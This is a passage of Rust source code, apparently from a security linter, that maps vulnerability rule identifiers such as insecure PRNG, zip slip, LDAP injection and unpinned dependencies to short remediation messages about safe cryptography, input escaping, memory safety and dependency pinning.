            "Use SHA-256/SHA-3/BLAKE3 for integrity hashing and Argon2id/scrypt for password hashing; never use MD5, MD4, SHA-1 or RIPEMD-160."
        }
        RuleId::InsecurePrng => {
            "Use a CSPRNG (`rand::rngs::OsRng` or `rand::thread_rng()` / `getrandom`) without constant seeds for tokens, keys, nonces and session IDs."
        }
        RuleId::ZipSlipTraversal => {
            "Use `file.enclosed_name()` for ZIP entries and verify canonicalized extraction paths remain inside the target directory before creating files."
        }
        RuleId::InsecureCookieFlags => {
            "Set `.http_only(true)`, `.secure(true)` and `.same_site(SameSite::Lax)` (or `Strict`) on authentication and session cookies."
        }
        RuleId::DynamicRegexDos => {
            "Escape untrusted strings with `regex::escape(...)` or enforce strict `.size_limit(...)` and input length caps on `RegexBuilder`."
        }
        RuleId::CleartextSecretLogging => {
            "Redact or hash secrets before logging, or log only non-sensitive metadata (such as key ID or byte length)."
        }
        RuleId::HttpHeaderInjection => {
            "Strip CR/LF, quotes and semicolons or validate header values against a strict ASCII allowlist before formatting `Set-Cookie` or `Content-Disposition`."
        }
        RuleId::NoSqlInjection => {
            "Pass fixed Redis command names (`redis::cmd(\"GET\").arg(val)`) and avoid interpolating untrusted operators into MongoDB/NoSQL queries."
        }
        RuleId::TemplateInjection => {
            "Compile templates from trusted static files at startup and pass user data solely as escaped template context variables."
        }
        RuleId::CodeScriptInjection => {
            "Never execute untrusted scripts, WASM modules or dynamic libraries without strict sandboxing, fuel limits and signed allowlists."
        }
        RuleId::LdapInjection => {
            "Escape untrusted values with `ldap3::ldap_escape(...)` before building LDAP search filters."
        }
        RuleId::EmailHeaderInjection => {
            "Strip `\\r` and `\\n` characters and validate recipient addresses with `lettre::Address::parse` before building messages."
        }
        RuleId::JwtExpirationDisabled => {
            "Keep `validation.validate_exp = true` and `validate_nbf = true` with a tight `leeway` (<= 60 seconds)."
        }
        RuleId::DebugAuthBypass => {
            "Remove environment-variable or debug auth bypass flags; use isolated test fixtures under `#[cfg(test)]` instead."
        }
        RuleId::BrokenCipherMode => {
            "Use authenticated encryption (`Aes256Gcm` or `ChaCha20Poly1305`) and RSA-OAEP instead of DES, RC4, ECB or PKCS#1 v1.5 encryption."
        }
        RuleId::StaticIvOrNonce => {
            "Generate a fresh random nonce per encryption with `OsRng` (or monotonic counter) and store it alongside the ciphertext."
        }
        RuleId::WeakAsymmetricKeySize => {
            "Use at least 2048-bit (preferably 3072/4096-bit) RSA keys or modern elliptic-curve cryptography (Ed25519 / P-256 / X25519)."
        }
        RuleId::WeakPasswordKdf => {
            "Hash passwords with Argon2id (recommended), scrypt, bcrypt cost >= 10, or PBKDF2-HMAC-SHA256 >= 600,000 iterations with random per-user salt."
        }
        RuleId::HardcodedCryptoKey => {
            "Load cryptographic signing and encryption keys from environment variables, KMS or hardware security modules at runtime."
        }
        RuleId::CleartextSecretTransmission => {
            "Use `https://` for all non-localhost outbound requests carrying credentials, bearer tokens or private payloads."
        }
        RuleId::WeakTlsProtocolVersion => {
            "Require TLS 1.2 or TLS 1.3 minimum (`Version::TLS_1_2` / `TLS_1_3`) in all TLS client and server configurations."
        }
        RuleId::UninitializedMemoryUb => {
            "Replace `mem::uninitialized()` with `MaybeUninit<T>` and initialize every byte via `.write(...)` before calling `.assume_init()`."
        }
        RuleId::CStringUseAfterFree => {
            "Bind `let c_str = CString::new(...)?;` to a local variable that outlives the FFI call before calling `c_str.as_ptr()`."
        }
        RuleId::FfiUncaughtPanicUb => {
            "Wrap `extern \"C\"` bodies in `std::panic::catch_unwind` and return an error code rather than panicking across FFI."
        }
        RuleId::MutableStaticGlobalUb => {
            "Replace `static mut` with `OnceLock`, `Mutex`, `RwLock` or `std::sync::atomic::Atomic*`."
        }
        RuleId::UncheckedZeroCopyDeser => {
            "Use validated `rkyv::check_archived_root` / `rkyv::access::<_, rkyv::rancor::Error>` on untrusted buffers instead of unchecked casts."
        }
        RuleId::DecompressionBomb => {
            "Wrap decompressors with `.take(MAX_DECOMPRESSED_BYTES)` before calling `read_to_end` / `read_to_string`."
        }
        RuleId::InsecureTempFile => {
            "Use `tempfile::NamedTempFile::new()` or `tempfile::tempdir()` to create unpredictable, owner-restricted temporary files."
        }
        RuleId::WorldWritablePermissions => {
            "Use restrictive permissions (`0o600` for secrets/files, `0o700` or `0o755` for directories) instead of `0o777` or `0o666`."
        }
        RuleId::DisabledBodyLimit => {
            "Set an explicit `DefaultBodyLimit::max(bytes)` or bounded `to_bytes(body, MAX_BYTES)` on every public endpoint."
        }
        RuleId::UnboundedAllocation => {
            "Cap untrusted lengths with `.min(MAX_CAPACITY)` or a dominating `if len > MAX { return Err(...); }` guard before `with_capacity`."
        }
        RuleId::HandlerMemoryLeak => {
            "Avoid `Box::leak` / `Vec::leak` / `mem::forget` on per-request allocations; use `Arc` or bounded caches instead."
        }
        RuleId::BlockingCallInAsync => {
            "Use `tokio::time::sleep`, async `reqwest::Client`, or offload blocking work to `tokio::task::spawn_blocking`."
        }
        RuleId::StdMutexAcrossAwait => {
            "Drop the `std::sync::MutexGuard` before `.await` (using a scoped block `{ ... }`) or switch to `tokio::sync::Mutex`."
        }
        RuleId::DebugDeriveOnSecretStruct => {
            "Implement `fmt::Debug` manually with redacted fields (`[REDACTED]`), or wrap secrets in `secrecy::SecretString`."
        }
        RuleId::HardcodedDbUriPassword => {
            "Inject database and broker credentials from environment variables or a secret manager rather than hardcoding URIs."
        }
        RuleId::ErrorDebugLeakInResponse => {
            "Log detailed internal errors server-side and return generic, safe error messages to HTTP clients."
        }
        RuleId::McpToolCommandInjection => {
            "Validate MCP tool arguments against strict allowlists, canonicalize file paths to workspace roots and block private-IP egress."
        }
        RuleId::SystemPromptInjection => {
            "Keep system prompts strictly static and pass untrusted user/external content in isolated user/data message roles with clear delimiters."
        }
        RuleId::BuildScriptSupplyChain => {
            "Avoid network downloads or shell scripts in `build.rs`; vendor audited sources or verify cryptographic SHA-256 digests."
        }
        RuleId::ExpressionInjection => {
            "Compile expressions from trusted static configuration or enforce strict AST/function allowlists before evaluation."
        }
        RuleId::CsvFormulaInjection => {
            "Prefix untrusted CSV cells starting with `=`, `+`, `-`, `@`, `\\t` or `\\r` with a leading single quote (`'`)."
        }
        RuleId::XmlXxe => {
            "Disable DTD and external entity resolution or use a non-validating parser (`quick-xml`) with strict size limits."
        }
        RuleId::UnrestrictedFileUpload => {
            "Generate a random UUID storage filename on the server and validate allowed MIME types and file sizes."
        }
        RuleId::CommandArgumentInjection => {
            "Insert `--` before untrusted positional arguments or reject arguments starting with `-`."
        }
        RuleId::HostHeaderInjection => {
            "Use a configured static `PUBLIC_ORIGIN` environment variable instead of trusting the HTTP `Host` header."
        }
        RuleId::WebSocketOriginMissing => {
            "Check `headers.get(ORIGIN)` against an explicit allowlist of trusted origins before calling `ws.on_upgrade(...)`."
        }
        RuleId::HttpClientNoTimeout => {
            "Build a shared `reqwest::Client::builder().timeout(Duration::from_secs(15)).connect_timeout(Duration::from_secs(5)).build()`."
        }
        RuleId::FilesystemToctou => {
            "Use atomic `OpenOptions::new().write(true).create_new(true).open(path)` instead of checking `.exists()` first."
        }
        RuleId::UnsafeNullPtrDeref => {
            "Verify `if ptr.is_null() { return ...; }` (or use `ptr.as_ref()`) before dereferencing raw pointers in `unsafe`."
        }
        RuleId::UnsafeSendSyncImpl => {
            "Document a `// SAFETY:` proof verifying exclusive ownership or atomic/mutex synchronization, or use safe wrappers."
        }
        RuleId::UntrustedDivideByZero => {
            "Use `checked_div` / `checked_rem` or reject zero with `if divisor == 0 { return Err(...); }` before dividing."
        }
        RuleId::HandlerLockPoisoning => {
            "Use `parking_lot::Mutex`, `tokio::sync::Mutex`, or recover cleanly via `.unwrap_or_else(|e| e.into_inner())`."
        }
        RuleId::SecretInQueryParam => {
            "Transmit credentials in `Authorization: Bearer ...` headers or HTTPS POST request bodies, never URL query strings."
        }
        RuleId::UnpinnedCargoDependency => {
            "Pin git dependencies to an exact commit hash (`rev = \"<40-char-sha>\"`) and specify explicit semver versions."
        }
    }
}
